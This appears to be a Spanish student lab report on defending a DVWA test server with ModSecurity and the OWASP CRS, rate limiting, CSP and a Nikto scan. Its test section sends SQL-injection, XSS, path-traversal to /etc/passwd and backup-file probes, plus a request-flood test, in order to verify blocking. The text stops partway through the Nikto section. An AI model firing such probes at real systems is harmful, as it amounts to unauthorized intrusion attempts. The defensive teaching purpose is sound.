# A1-SegWeb — Seguridad en Web

## Guía detallada e informe técnico

**Módulo:** Seguretat a Sistemes, Xarxes i Serveis (ASIX 2)
**Alumno:** Dragos
**Fecha:** 30/11/2026
**Entorno:** VM Debian 13 (trixie) `debiandragosmaster`

> Este documento es a la vez **guía paso a paso** (para reproducir el laboratorio desde cero) e **informe técnico** con los resultados obtenidos.

---

## Índice

1. [Infraestructura desplegada](#1-infraestructura-desplegada)
2. [(A) Análisis de amenazas y medidas de protección](#2-a-análisis-de-amenazas-y-medidas-de-protección)
3. [Preparación del entorno](#3-preparación-del-entorno)
4. [(B) Instalación y configuración de ModSecurity + OWASP CRS](#4-b-instalación-y-configuración-de-modsecurity--owasp-crs)
5. [(C) Pruebas del WAF: DetectionOnly y modo bloqueo](#5-c-pruebas-del-waf-detectiononly-y-modo-bloqueo)
6. [Protección frente a exceso de peticiones (rate-limit)](#6-protección-frente-a-exceso-de-peticiones-rate-limit)
7. [(D) Content Security Policy (CSP)](#7-d-content-security-policy-csp)
8. [(E) Auditoría con escáner de vulnerabilidades (Nikto)](#8-e-auditoría-con-escáner-de-vulnerabilidades-nikto)
9. [(F) Protección externa: Cloudflare](#9-f-protección-externa-cloudflare)
10. [Incidencias encontradas y solución](#10-incidencias-encontradas-y-solución)
11. [Conclusiones](#11-conclusiones)
12. [Anexo: archivos de configuración finales](#12-anexo-archivos-de-configuración-finales)
13. [Anexo: pruebas en tiempo real y scripts de verificación](#13-anexo-pruebas-en-tiempo-real-y-scripts-de-verificación)

---

## 1. Infraestructura desplegada

### 1.1 Diagrama

```
                         Internet
                            │
                  ┌─────────┴─────────┐
                  │  Red física / PC  │  DNS 192.168.111.1
                  │  anfitrión (VBox) │
                  └─────────┬─────────┘
                            │ NAT VirtualBox
                            │
   ┌────────────────────────┴──────────────────────────────────────┐
   │  debiandragosmaster  (Debian 13 trixie)                        │
   │                                                                │
   │  enp0s3  10.0.2.15/24   ── salida a Internet (masquerade)     │
   │  enp0s8  192.168.6.123/24 ── LAN interna                       │
   │                                                                │
   │  Servicios:                                                    │
   │   • Kea DHCPv4 ........ reparte IPs en 192.168.6.0/24          │
   │   • BIND9 (named) ..... DNS interno webdragos.local            │
   │   • nftables .......... firewall + NAT + anti-flood            │
   │   • NGINX 1.26.3 ...... servidor web                           │
   │       └ ModSecurity v3 + OWASP CRS 4 (WAF)                     │
   │       └ limit_req (rate-limit L7)                              │
   │       └ CSP + cabeceras de seguridad                           │
   │   • PHP 8.4-FPM ....... ejecución PHP                          │
   │   • MariaDB 11.8 ...... base de datos de DVWA                  │
   │                                                                │
   │  Sitios web:                                                   │
   │   • 192.168.6.123 ............ DVWA (app de pruebas)           │
   │   • web1 / web2 / php / db .webdragos.local (entorno empresa)  │
   └────────────────────────────────┬───────────────────────────────┘
                                    │ enp0s8
                          ┌─────────┴─────────┐
                          │  Clientes LAN     │  IP por Kea DHCP
                          │  192.168.6.0/24   │  (navegador, curl, ab)
                          └───────────────────┘
```

### 1.2 Flujo de una petición HTTP

```
Cliente ─▶ nftables (input: anti-flood L4 → accept 80/443 solo por enp0s8)
        ─▶ NGINX (limit_req: 10 r/s + ráfaga 20 → 429 si se supera)
        ─▶ ModSecurity + CRS (anomaly scoring → 403 si ≥ 5 puntos)
        ─▶ location: bloqueo de archivos ocultos (.git, .env…) → 404
        ─▶ PHP-FPM (DVWA) ─▶ MariaDB
        ◀─ respuesta + CSP + X-Content-Type-Options + Referrer-Policy + Permissions-Policy
```

---

## 2. (A) Análisis de amenazas y medidas de protección

### 2.1 Identificación de amenazas (apartado 1)

| Amenaza detectada | Riesgo para el servicio | Medida de protección |
|---|---|---|
| **Inyección SQL** | El atacante puede leer, modificar o borrar datos de la BD (usuarios, contraseñas), saltarse el login (`' OR '1'='1`) e incluso, según permisos, leer archivos o ejecutar comandos en el servidor. Compromete **confidencialidad e integridad**. | WAF (ModSecurity + CRS, reglas 942xxx). En la aplicación: consultas preparadas y usuario de BD con mínimos privilegios. |
| **XSS** | Ejecución de JavaScript en el navegador de otros usuarios: robo de cookies de sesión, suplantación, redirección a phishing, modificación de la página (*defacement*), keylogging. | WAF (reglas 941xxx) + **CSP** que impide ejecutar scripts inline o de orígenes no autorizados. En la aplicación: escapar la salida. |
| **Escaneo de directorios** | Descubrir rutas y archivos no enlazados: paneles de administración, `.git`, `phpinfo.php`, versiones de software, estructura interna. Es la fase de reconocimiento previa a un ataque. | Rate-limit (NGINX + nftables), bloqueo de archivos ocultos, el WAF bloquea las peticiones con patrones de escáner. |
| **Exceso de peticiones** | Agota CPU, memoria, conexiones de PHP-FPM y de la BD → el servicio deja de responder a usuarios legítimos (**DoS**). Afecta a la **disponibilidad**. | `limit_req` en NGINX (L7), límite de conexiones nuevas por IP en nftables (L4), CDN/anti-DDoS externo (Cloudflare). |
| **Acceso a copias de seguridad** | Archivos como `backup.sql`, `config.php.bak` o `.env` pueden revelar el **dump completo de la BD**, credenciales, claves de API y el código fuente. | WAF (920440 extensiones restringidas, 930130 archivos restringidos), bloqueo de archivos ocultos en NGINX, no guardar backups en el webroot. |

### 2.2 Selección de mecanismos (apartado 2)

**CDN (Content Delivery Network).** Red de servidores distribuidos geográficamente que guardan copias en caché del contenido (imágenes, CSS, JS, páginas estáticas). El usuario recibe el contenido del nodo más cercano: menos latencia, menos carga en el servidor de origen y, como efecto secundario, el origen queda "escondido" detrás de la CDN.

**Protección anti-DDoS.** Conjunto de técnicas para absorber o filtrar ataques de denegación de servicio distribuidos. Actúa a varios niveles: volumétrico (L3/L4, inundaciones UDP/SYN) y de aplicación (L7, inundaciones HTTP). Se basa en mucha capacidad de red, filtrado por reputación, *challenges* y limitación de tasa.

**Web Application Firewall (WAF).** Cortafuegos que entiende HTTP: inspecciona URL, cabeceras, parámetros y cuerpo de las peticiones y las compara con reglas (firmas y anomalías) para detectar SQLi, XSS, LFI, RCE, etc. Puede solo registrar (*DetectionOnly*) o bloquear.

**Content Security Policy (CSP).** Cabecera HTTP de respuesta con la que el servidor indica al **navegador** desde qué orígenes puede cargar y ejecutar scripts, estilos, imágenes, iframes, etc. Si se inyecta un script, el navegador se niega a ejecutarlo.

**¿WAF externo (Cloudflare) vs. WAF en nuestro servidor?**

| | WAF externo (Cloudflare) | WAF local (ModSecurity) |
|---|---|---|
| Dónde filtra | En el borde de Internet, antes de llegar a nuestra red | En nuestro servidor, cuando el tráfico ya ha llegado |
| DDoS volumétrico | Lo absorbe | No sirve: el enlace se satura antes |
| Recursos | No consume los nuestros | Consume CPU/RAM del servidor |
| Control y personalización | Limitado a lo que ofrece el servicio | Total: reglas, exclusiones, logs propios |
| Privacidad | El proveedor descifra el TLS | Los datos no salen de nuestra infraestructura |
| Bypass | Si se descubre la IP de origen, se puede saltar | No se puede saltar: está en el propio servidor |
| Mantenimiento | Gestionado por el proveedor | Lo mantenemos nosotros |

**¿Un WAF sustituye a las medidas de seguridad del desarrollador?** **No.** El WAF es una capa de mitigación que trabaja con patrones conocidos: se puede evadir con codificaciones o variantes no contempladas, no entiende la lógica de negocio (por ejemplo, un IDOR: cambiar `?id=5` por `?id=6` es una petición "limpia") y puede generar falsos positivos que obliguen a relajar reglas. La vulnerabilidad sigue existiendo en el código: si se desactiva el WAF o se encuentra un bypass, la aplicación queda expuesta. Lo correcto es **defensa en profundidad**: código seguro (consultas preparadas, escapado de salida, validación de entrada) + WAF + CSP + firewall + monitorización.

---

## 3. Preparación del entorno

### 3.1 Comprobación del sistema

```bash
cat /etc/os-release | head -3        # Debian GNU/Linux 13 (trixie)
sudo nginx -v                        # nginx version: nginx/1.26.3
sudo nft list ruleset
ip -br a
```

> ℹ️ `nginx -v` sin `sudo` da "orden no encontrada" porque el binario está en `/usr/sbin`, que no está en el PATH de un usuario normal.

**Estado inicial del firewall (nftables):** política `drop` en `input` y `forward`, SSH abierto, DHCP (67/udp) y DNS (53) abiertos solo en `enp0s8`, NAT `masquerade` de la LAN hacia `enp0s3`. El puerto 80 **no** estaba abierto.

### 3.2 Instalación de paquetes

```bash
sudo apt update
sudo apt install nginx libnginx-mod-http-modsecurity libmodsecurity3 \
     php-fpm php-mysql php-gd mariadb-server git curl
ls /etc/nginx/modules-enabled/ | grep -i modsec    # 50-mod-http-modsecurity.conf
ls /run/php/                                       # php8.4-fpm.sock
```

| Paquete | Función |
|---|---|
| `nginx` | Servidor web |
| `libmodsecurity3` | Motor de ModSecurity v3 (librería) |
| `libnginx-mod-http-modsecurity` | Conector que integra ModSecurity en NGINX |
| `php-fpm`, `php-mysql`, `php-gd` | Ejecución de PHP para la app de pruebas |
| `mariadb-server` | Base de datos |

### 3.3 Abrir HTTP en nftables (solo LAN)

Se añade la regla **antes** de la línea de log de paquetes descartados:

```bash
sudo cp /etc/nftables.conf /etc/nftables.conf.bak
sudo sed -i '/limit rate 5\/minute/i\                iifname "enp0s8" tcp dport { 80, 443 } ct state new accept' /etc/nftables.conf
sudo nft -c -f /etc/nftables.conf && sudo systemctl restart nftables
sudo nft list chain inet filter input
```

> 🔒 El servicio web **solo es accesible desde la LAN interna** (`enp0s8`). Desde `enp0s3` sigue aplicándose la política `drop`. Es la primera medida de seguridad a nivel de infraestructura.

### 3.4 Aplicación web de pruebas: DVWA

DVWA (*Damn Vulnerable Web Application*) es una aplicación PHP+MySQL **deliberadamente vulnerable**, ideal para probar SQLi y XSS. Por eso solo escucha en la IP interna.

```bash
sudo git clone --depth 1 https://github.com/digininja/DVWA.git /var/www/dvwa
sudo cp /var/www/dvwa/config/config.inc.php.dist /var/www/dvwa/config/config.inc.php
sudo chown -R www-data:www-data /var/www/dvwa

sudo mariadb -e "CREATE DATABASE dvwa;
CREATE USER 'dvwa'@'localhost' IDENTIFIED BY 'p@ssw0rd';
GRANT ALL ON dvwa.* TO 'dvwa'@'localhost'; FLUSH PRIVILEGES;"

sudo mariadb -e "SELECT user,host FROM mysql.user WHERE user='dvwa';"
```

Inicialización: desde un navegador de la LAN, abrir `http://192.168.6.123/setup.php` → **Create / Reset Database**. Login: `admin` / `password`.

---

## 4. (B) Instalación y configuración de ModSecurity + OWASP CRS

### 4.1 Descarga del OWASP Core Rule Set v4

```bash
sudo mkdir -p /etc/nginx/modsec
cd /etc/nginx/modsec
sudo git clone --depth 1 https://github.com/coreruleset/coreruleset.git crs
sudo cp crs/crs-setup.conf.example crs/crs-setup.conf
ls crs/rules/*.conf | wc -l          # 27 archivos de reglas
```

### 4.2 Configuración base de ModSecurity

```bash
sudo curl -sSfo modsecurity.conf https://raw.githubusercontent.com/owasp-modsecurity/ModSecurity/v3/master/modsecurity.conf-recommended
sudo curl -sSfo unicode.mapping  https://raw.githubusercontent.com/owasp-modsecurity/ModSecurity/v3/master/unicode.mapping

sudo sed -i 's/^SecRuleEngine .*/SecRuleEngine DetectionOnly/' modsecurity.conf
sudo sed -i 's#^SecAuditLog .*#SecAuditLog /var/log/nginx/modsec_audit.log#' modsecurity.conf
sudo sed -i 's/^SecAuditLogParts .*/SecAuditLogParts ABIJDEFHZ/' modsecurity.conf

# Compatibilidad con libmodsecurity3 de Debian 13 (ver incidencia 10.2)
sudo sed -i 's/%{MULTIPART_DUPLICATE_PART_HEADER}//' modsecurity.conf
```

Directivas clave:

| Directiva | Valor | Significado |
|---|---|---|
| `SecRuleEngine` | `DetectionOnly` → luego `On` | Solo registrar / registrar y bloquear |
| `SecAuditEngine` | `RelevantOnly` | Solo audita transacciones que disparan reglas o dan error |
| `SecAuditLog` | `/var/log/nginx/modsec_audit.log` | Log de auditoría detallado |
| `SecAuditLogParts` | `ABIJDEFHZ` | Secciones guardadas: cabeceras, cuerpo de petición, respuesta, reglas disparadas (H) |

### 4.3 Archivo principal que carga todo

```bash
sudo tee /etc/nginx/modsec/main.conf > /dev/null <<'EOF'
Include /etc/nginx/modsec/modsecurity.conf
Include /etc/nginx/modsec/crs/crs-setup.conf
Include /etc/nginx/modsec/crs/rules/*.conf
EOF
```

### 4.4 Activación global en NGINX

ModSecurity se activa en el contexto `http` para que proteja **todos** los sitios (DVWA, web1, web2, php, db):

```bash
sudo tee /etc/nginx/conf.d/modsecurity.conf > /dev/null <<'EOF'
modsecurity on;
modsecurity_rules_file /etc/nginx/modsec/main.conf;
EOF
```

Log de auditoría con permisos para los workers (corren como `www-data`):

```bash
sudo touch /var/log/nginx/modsec_audit.log
sudo chown www-data:adm /var/log/nginx/modsec_audit.log
```

Para que las alertas también aparezcan en `error.log`, se baja su nivel a `warn`:

```bash
sudo sed -i 's#^error_log /var/log/nginx/error.log;#error_log /var/log/nginx/error.log warn;#' /etc/nginx/nginx.conf
```

### 4.5 Verificación

```bash
sudo nginx -t && sudo systemctl restart nginx
sudo journalctl -u nginx --since "2 min ago" --no-pager | grep "rules loaded"
```

**Resultado:**

```
ModSecurity-nginx v1.0.3 (rules loaded inline/local/remote: 0/861/0)
```

✅ ModSecurity integrado en NGINX y **861 reglas del CRS cargadas**.

### 4.6 Archivos de configuración modificados

| Archivo | Función |
|---|---|
| `/etc/nftables.conf` | Apertura de 80/443 solo en LAN + regla anti-flood |
| `/etc/nginx/nginx.conf` | Nivel del `error_log` a `warn` |
| `/etc/nginx/conf.d/modsecurity.conf` | Activa ModSecurity globalmente |
| `/etc/nginx/conf.d/ratelimit.conf` | Rate-limit global por IP |
| `/etc/nginx/sites-available/dvwa` | Virtual host de DVWA, CSP, cabeceras, bloqueo de archivos ocultos |
| `/etc/nginx/modsec/main.conf` | Orden de carga: motor → setup CRS → reglas |
| `/etc/nginx/modsec/modsecurity.conf` | Configuración del motor (modo, logs, límites de cuerpo) |
| `/etc/nginx/modsec/unicode.mapping` | Tabla de decodificación Unicode usada por el motor |
| `/etc/nginx/modsec/crs/crs-setup.conf` | Configuración del CRS: nivel de paranoia (PL1), umbrales de anomalía (5 entrada / 4 salida) |
| `/etc/nginx/modsec/crs/rules/*.conf` | Reglas OWASP CRS (920 protocolo, 930 LFI, 932 RCE, 941 XSS, 942 SQLi, 949 evaluación…) |

### 4.7 Cómo funciona el CRS: *anomaly scoring*

Las reglas del CRS **no bloquean individualmente**. Cada regla que coincide **suma puntos** a una puntuación de anomalía (crítica = 5, error = 4, aviso = 3, nota = 2). Al final de la fase 2, la regla **949110** compara la puntuación total con el umbral (`inbound_anomaly_score_threshold = 5` por defecto) y decide si se bloquea. Esto reduce falsos positivos: una coincidencia leve aislada no bloquea.

---

## 5. (C) Pruebas del WAF: DetectionOnly y modo bloqueo

### 5.1 Peticiones de prueba (apartado 5)

Cada petición lleva una cabecera `X-Prueba: N` para localizarla después en el log de auditoría.

```bash
sudo truncate -s 0 /var/log/nginx/modsec_audit.log
S=http://192.168.6.123

echo "1 normal:     $(curl -s -o /dev/null -w '%{http_code}' -H 'X-Prueba: 1' $S/login.php)"
echo "2 SQLi:       $(curl -s -o /dev/null -w '%{http_code}' -H 'X-Prueba: 2' -G $S/login.php --data-urlencode "id=1' OR '1'='1")"
echo "3 XSS:        $(curl -s -o /dev/null -w '%{http_code}' -H 'X-Prueba: 3' -G $S/login.php --data-urlencode 'q=<script>alert(1)</script>')"
echo "4 admin:      $(curl -s -o /dev/null -w '%{http_code}' -H 'X-Prueba: 4' $S/admin/panel-inexistente)"
echo "5 parámetro:  $(curl -s -o /dev/null -w '%{http_code}' -H 'X-Prueba: 5' -G $S/login.php --data-urlencode 'file=../../../../etc/passwd')"
echo "6 backup:     $(curl -s -o /dev/null -w '%{http_code}' -H 'X-Prueba: 6' $S/backup.sql)"
```

### 5.2 Extracción de las reglas activadas por prueba

libmodsecurity v3 separa cada transacción del log de auditoría con una línea `---XXXXXXXX---A--`. Este script agrupa las reglas por prueba:

```bash
for n in 1 2 3 4 5 6; do
  echo "== Prueba $n =="
  sudo awk -v n="$n" '
    /^---[A-Za-z0-9]+---A--$/ { if (rec ~ "X-Prueba: "n"\n") printf "%s", rec; rec="" }
    { rec = rec $0 "\n" }
    END { if (rec ~ "X-Prueba: "n"\n") printf "%s", rec }
  ' /var/log/nginx/modsec_audit.log \
  | grep -oE '\[id "[0-9]+"\] |\[msg "[^"]+"\]' | paste - - | sort -u
done
```

### 5.3 Resultados en modo DetectionOnly (apartado 4 y 5)

| # | Petición enviada | HTTP | Reglas activadas | Puntuación | Explicación |
|---|---|---|---|---|---|
| 1 | `GET /login.php` | 200 | 920350 | 3 | Solo avisa de que el `Host` es una IP numérica. 3 < 5 → no se alcanza el umbral; no hay alerta 949110. |
| 2 | `GET /login.php?id=1' OR '1'='1` | 200 | 942100, 949110 | 8 | *libinjection* reconoce la tautología SQL típica de bypass de login. |
| 3 | `GET /login.php?q=<script>alert(1)</script>` | 200 | 941100, 941110, 941160, 941390, 949110 | 23 | Varias reglas XSS coinciden: libinjection, etiqueta `<script>`, inyección HTML, método JavaScript. |
| 4 | `GET /admin/panel-inexistente` | 404 | 920350 | 3 | **No detectado.** Una ruta inexistente no contiene ningún patrón de ataque; el CRS inspecciona contenido, no comportamiento. |
| 5 | `GET /login.php?file=../../../../etc/passwd` | 200 | 930100, 930110, 930120, 932160, 949110 | 33 | Path traversal (`../`) + acceso a archivo del sistema (`/etc/passwd`) + patrón de shell Unix. |
| 6 | `GET /backup.sql` | 404 | 920440, 949110 | 8 | La extensión `.sql` está en la lista de extensiones restringidas del CRS. |

En DetectionOnly **todas las peticiones llegan a la aplicación** (200/404); la detección solo se ve en los logs.

```bash
mkdir -p ~/evidencias
sudo cp /var/log/nginx/modsec_audit.log ~/evidencias/audit_detectiononly.log
```

**¿Por qué es recomendable probar y adaptar las reglas antes de activar el bloqueo?**
Porque cada aplicación es distinta y el CRS es genérico. En DetectionOnly se observa durante un tiempo qué reglas saltan con **tráfico legítimo real** (formularios con apóstrofos, campos con HTML, APIs con JSON, nombres como "O'Brien"…). Así se crean exclusiones o se ajusta el nivel de paranoia **antes** de que los falsos positivos bloqueen a usuarios reales. Activar el bloqueo directamente en producción puede tumbar funcionalidades críticas. En nuestro caso ya vemos un ejemplo: la regla 920350 salta en **todas** las peticiones solo por acceder por IP.

### 5.4 Activación del bloqueo (apartado 6)

```bash
sudo sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' /etc/nginx/modsec/modsecurity.conf
grep '^SecRuleEngine' /etc/nginx/modsec/modsecurity.conf        # SecRuleEngine On
sudo nginx -t && sudo systemctl restart nginx
sudo truncate -s 0 /var/log/nginx/modsec_audit.log
# ... repetir las 6 peticiones del apartado 5.1 ...
sudo grep "Access denied" /var/log/nginx/error.log | tail -2
```

**Resultado obtenido:**

```
1 normal:     200
2 SQLi:       403
3 XSS:        403
4 admin:      404
5 parámetro:  403
6 backup:     403
```

**Evidencia en `error.log`:**

```
ModSecurity: Access denied with code 403 (phase 2). Matched "Operator `Ge' with parameter `5'
against variable `TX:BLOCKING_INBOUND_ANOMALY_SCORE' (Value: `33' ) [file ".../REQUEST-949-
BLOCKING-EVALUATION.conf"] [id "949110"] [msg "Inbound Anomaly Score Exceeded (Total Score: 33)"]
[ver "OWASP_CRS/4.32.0-dev"] ... client: 192.168.6.123, request: "GET /login.php?file=..%2f..%2f
..%2f..%2fetc%2fpasswd HTTP/1.1"
```

```bash
sudo cp /var/log/nginx/modsec_audit.log ~/evidencias/audit_bloqueo.log
```

### 5.5 Tabla comparativa

| Prueba | DetectionOnly | Modo bloqueo | ¿Se ha bloqueado? |
|---|---|---|---|
| Petición normal | 200 · 920350 (3 pts) | 200 | No (correcto) |
| SQL Injection | 200 · 942100 (8 pts) | **403** | **Sí** |
| XSS | 200 · 941xxx (23 pts) | **403** | **Sí** |
| Ruta sospechosa `/admin/...` | 404 · 920350 (3 pts) | 404 | **No** (no detectada) |
| Parámetro sospechoso `../etc/passwd` | 200 · 930xxx/932160 (33 pts) | **403** | **Sí** |
| Backup `.sql` (extra) | 404 · 920440 (8 pts) | **403** | **Sí** |

### 5.6 Preguntas

**¿Qué diferencia habéis observado entre los dos modos?**
Las reglas evaluadas y las alertas generadas son **idénticas**. La diferencia es la acción: en DetectionOnly la petición llega a PHP y la respuesta es normal (200/404); en modo bloqueo la regla 949110 corta la transacción en la **fase 2** (tras analizar el cuerpo de la petición, antes de pasarla al backend) y NGINX devuelve **403 Forbidden**. Además, el mensaje en el log cambia de `Warning` a `Access denied with code 403`.

**¿Todas las peticiones sospechosas han sido bloqueadas?**
**No.** La petición a `/admin/panel-inexistente` pasó (404). El CRS busca patrones de ataque en el contenido; un intento de acceso a una ruta que no existe no lo es. Tampoco detectaría ataques de lógica de negocio, ataques ofuscados con técnicas de evasión no contempladas o un escaneo lento. Por eso se complementa con rate-limit y otras capas.

**¿Podría una petición legítima ser bloqueada por error?**
**Sí** (falso positivo). Ejemplo real de nuestro laboratorio: la regla 920350 suma 3 puntos a **cualquier** petición hecha por IP. Bastaría con que un usuario legítimo escribiera en un formulario algo que sume 2 puntos más (un apóstrofo en un apellido, la palabra "select" en un comentario, un fragmento de código en un foro técnico) para alcanzar 5 y ser bloqueado.

**¿Qué consecuencias tendría un falso positivo en una empresa?**
Clientes que no pueden registrarse, iniciar sesión o completar una compra → **pérdida de ventas**; aumento de incidencias en soporte; daño a la imagen y la confianza; empleados que no pueden usar aplicaciones internas; y, a la larga, presión para **desactivar el WAF**, lo que deja el servicio sin protección. Por eso se ajustan las reglas con exclusiones específicas en lugar de desactivarlas.

---

## 6. Protección frente a exceso de peticiones (rate-limit)

El escenario menciona "un número elevado de peticiones desde determinadas IPs" y el CRS no lo cubre (prueba 4). Se aplican **dos capas**:

| Capa | Dónde | Qué limita | Ventaja |
|---|---|---|---|
| L4 | nftables | Conexiones TCP nuevas por IP | Descarta antes de llegar a NGINX, coste mínimo |
| L7 | NGINX `limit_req` | Peticiones HTTP por IP (aunque reutilicen la conexión keep-alive) | Responde con 429, registra en log, granularidad por URL si se quiere |

### 6.1 NGINX `limit_req` (global)

```bash
sudo tee /etc/nginx/conf.d/ratelimit.conf > /dev/null <<'EOF'
limit_req_zone $binary_remote_addr zone=porip:10m rate=10r/s;
limit_req zone=porip burst=20 nodelay;
limit_req_status 429;
limit_req_log_level warn;
EOF
sudo nginx -t && sudo systemctl restart nginx
```

- `zone=porip:10m`: tabla en memoria compartida indexada por IP (~160.000 IPs).
- `rate=10r/s`: 10 peticiones por segundo por IP.
- `burst=20 nodelay`: admite una ráfaga de 20 sin retrasarlas; el exceso se rechaza.
- `limit_req_status 429`: código *Too Many Requests* en lugar del 503 por defecto.

**Prueba:**

```bash
for i in $(seq 1 60); do curl -s -o /dev/null -w '%{http_code}\n' http://192.168.6.123/login.php; done | sort | uniq -c
```

**Resultado:**

```
     27 200
     33 429
```

```
[warn] limiting requests, excess: 20.620 by zone "porip", client: 192.168.6.123,
       server: _, request: "GET /login.php HTTP/1.1"
```

### 6.2 nftables: límite de conexiones nuevas por IP

```bash
sudo cp /etc/nftables.conf /etc/nftables.conf.bak2
sudo sed -i '/^table inet filter {/a\
        set http_flood {\
                type ipv4_addr\
                flags dynamic\
                timeout 1m\
                size 65535\
        }' /etc/nftables.conf
sudo sed -i '/tcp dport { 80, 443 } ct state new accept/i\
                iifname "enp0s8" tcp dport { 80, 443 } ct state new add @http_flood { ip saddr limit rate over 30/second burst 60 packets } counter drop' /etc/nftables.conf
sudo nft -c -f /etc/nftables.conf && sudo systemctl restart nftables
sudo nft list table inet filter
sudo nft list table ip nat        # comprobar que el NAT sigue intacto
```

Funcionamiento: cada IP que abre conexiones nuevas al 80/443 se registra en el set dinámico `http_flood` con su propio contador; si supera **30 conexiones nuevas/s** (ráfaga de 60), los paquetes SYN siguientes se descartan. La entrada caduca al minuto.

**Prueba desde un cliente de la LAN** (el tráfico desde el propio servidor entra por `lo` y no pasa por esta regla):

```bash
# Cliente
sudo apt install apache2-utils
ab -n 3000 -c 100 http://192.168.6.123/login.php
# Servidor
sudo nft list set inet filter http_flood                       # aparece la IP del cliente
sudo nft list chain inet filter input | grep http_flood        # el contador de drops sube
```

---

## 7. (D) Content Security Policy (CSP)

### 7.1 Configuración

En `/etc/nginx/sites-available/dvwa` (ver configuración completa en el anexo):

```nginx
add_header Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'" always;
```

| Directiva | Efecto |
|---|---|
| `default-src 'self'` | Por defecto, cualquier recurso solo desde el propio servidor |
| `script-src 'self'` | Solo scripts de archivos del propio dominio. **Bloquea scripts inline y de CDNs externos** |
| `style-src 'self' 'unsafe-inline'` | CSS propio e inline (DVWA lo necesita para verse bien) |
| `img-src 'self' data:` | Imágenes propias y embebidas en base64 |
| `object-src 'none'` | Prohíbe `<object>`/`<embed>` (Flash, plugins) |
| `base-uri 'self'` | Impide inyectar `<base>` para redirigir rutas relativas |
| `frame-ancestors 'none'` | Nadie puede meter la web en un iframe → anti-clickjacking (sustituye a X-Frame-Options) |
| `form-action 'self'` | Los formularios solo pueden enviarse al propio dominio → evita exfiltrar credenciales |
| `always` | Añade la cabecera también en respuestas de error (403, 404…) |

> ⚠️ En NGINX, si un bloque `server` o `location` define algún `add_header`, **anula todos los heredados** del nivel superior. Por eso todas las cabeceras de seguridad están juntas en el mismo bloque.

### 7.2 Comprobación de la cabecera

```bash
sudo nginx -t && sudo systemctl restart nginx
for i in 1 2 3 4 5; do curl -sI http://192.168.6.123/login.php | grep -c Content-Security; done   # 1 1 1 1 1
curl -sI http://192.168.6.123/login.php
```

```
HTTP/1.1 200 OK
Server: nginx
...
Set-Cookie: security=impossible; path=/; HttpOnly
Set-Cookie: PHPSESSID=...; path=/; HttpOnly; SameSite=Strict
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'
```

### 7.3 Comportamiento del navegador ante un origen no autorizado

Página de prueba:

```bash
sudo tee /var/www/dvwa/csp_test.html > /dev/null <<'EOF'
<!DOCTYPE html>
<html><head><title>Prueba CSP</title></head>
<body>
<h1>Prueba CSP</h1>
<p id="r">Si CSP funciona, este texto NO cambia.</p>
<script>document.getElementById('r').innerText = 'Script inline ejecutado (CSP no activo)';</script>
<script src="https://cdn.jsdelivr.net/npm/jquery@3.7.1/dist/jquery.min.js"></script>
</body></html>
EOF
```

Desde un cliente de la LAN: `http://192.168.6.123/csp_test.html` con F12 → Consola. El navegador muestra:

- `Refused to execute inline script because it violates the following Content Security Policy directive: "script-src 'self'"…`
- `Refused to load the script 'https://cdn.jsdelivr.net/…' because it violates… "script-src 'self'"`

El texto del párrafo **no cambia**: ningún script se ha ejecutado.

### 7.4 Preguntas

**¿Qué función desempeña CSP frente a XSS?**
Limita **qué código puede ejecutar el navegador**. Aunque un atacante consiga inyectar `<script>…</script>` en la página, el navegador se niega a ejecutarlo porque no procede de un origen autorizado (los scripts inline están prohibidos y los externos solo se permiten desde `'self'`). También impide cargar scripts desde el servidor del atacante y enviar formularios a dominios externos.

**¿CSP elimina la vulnerabilidad XSS de la aplicación?**
**No.** La vulnerabilidad sigue en el código: la aplicación sigue insertando la entrada del usuario sin escapar. CSP solo **mitiga la explotación** en navegadores que la soportan. Si la política es débil (`'unsafe-inline'` en `script-src`, comodines, dominios de CDN que alojan JSONP…), se puede eludir, y sigue siendo posible la inyección de HTML no ejecutable (formularios falsos, *defacement*).

**¿Diferencia entre detectar con ModSecurity y limitar la ejecución con CSP?**

| | ModSecurity | CSP |
|---|---|---|
| Dónde actúa | Servidor, sobre la **petición** entrante | Navegador, sobre la **respuesta** ya renderizada |
| Cómo | Busca patrones de ataque y bloquea la petición | Define qué recursos se pueden cargar/ejecutar |
| Contra qué | XSS reflejado con patrones conocidos (y SQLi, LFI…) | Cualquier script no autorizado, aunque el payload esté ofuscado o venga de la BD (XSS almacenado) |
| Punto débil | Evasión con codificaciones, falsos positivos | Depende del navegador y de que la política sea estricta |

**¿Por qué CSP es una capa de defensa adicional?**
Porque actúa **después** de que las demás capas hayan fallado. Si un payload XSS supera el WAF (por ofuscación o porque se almacenó en la BD por otra vía) y el desarrollador no lo escapó, CSP es la última barrera en el navegador de la víctima. Es independiente de las otras capas: un fallo en una no anula las demás (**defensa en profundidad**).

---

## 8. (E) Auditoría con escáner de vulnerabilidades (Nikto)

### 8.1 Instalación

Nikto es un escáner de servidores web de código abierto, referenciado en los recursos de OWASP.

```bash
sudo apt install perl libnet-ssleay-perl libjson-perl libxml-writer-perl libio-socket-ssl-perl
git clone --depth 1 https://github.com/sullo/nikto.git ~/nikto
~/nikto/program/nikto.pl -Version          # Nikto 2.6.1
```

### 8.2 Metodología: tres escaneos

| Escaneo | Estado | Objetivo |
|---|---|---|
| **A** | Todas las protecciones activas | Medir cuánto frenan el WAF y el rate-limit a un escáner |
| **B** | WAF en DetectionOnly + rate-limit desactivado | Ver las vulnerabilidades reales de la aplicación/servidor |
| **C** | Igual que B, pero tras aplicar medidas correctoras | Demostrar que las correcciones funcionan por sí mismas |

Comando base (cambiando el nombre del archivo de salida):

```bash
cd ~/nikto/program
./nikto.pl -h http://192.168.6.123 -maxtime 10m -o ~/evidencias/nikto_X.htm -Format htm | tee ~/evidencias/nikto_X.txt
```

Desactivar/reactivar protecciones para B y C:

```bash
# Desactivar (temporal)
sudo sed -i 's/^SecRuleEngine .*/SecRuleEngine DetectionOnly/' /etc/nginx/modsec/modsecurity.conf
sudo mv /etc/nginx/conf.d/ratelimit.conf /etc/nginx/conf.d/ratelimit.conf.off
sudo nginx -t && sudo systemctl restart nginx
# Reactivar
sudo sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' /etc/nginx/modsec/modsecurity.conf
sudo mv /etc/nginx/conf.d/ratelimit.conf.off /etc/nginx/conf.d/ratelimit.conf
